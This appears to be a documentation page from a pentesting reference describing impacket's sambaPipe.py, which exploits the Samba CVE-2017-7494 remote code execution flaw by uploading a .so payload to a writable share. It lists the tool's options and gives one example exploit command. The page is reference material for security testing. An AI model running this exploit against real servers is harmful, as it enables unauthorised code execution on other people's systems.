---
authors: ShutdownRepo
category: impacket
---

# sambaPipe.py

[sambaPipe.py](https://github.com/fortra/impacket/blob/master/examples/sambaPipe.py) exploits the Samba **is_known_pipename()** remote code execution vulnerability ([CVE-2017-7494](https://www.samba.org/samba/security/CVE-2017-7494.html)) by uploading a shared object and making the Samba server load it.

## Commons

<!--@include: ./_auth-options.md-->

## Specificities

* positional `[[domain/]username[:password]@]target`.
* `-so FILE`: the `.so` payload to upload and load.
* `-target-ip`, `-port` (`139`/`445`).

```bash
# Exploit a vulnerable Samba server
sambaPipe.py -so payload.so 'user:password@target'
```

> [!TIP]
> Requires a writable share and a vulnerable Samba (3.5.0 to 4.x, pre-patch).
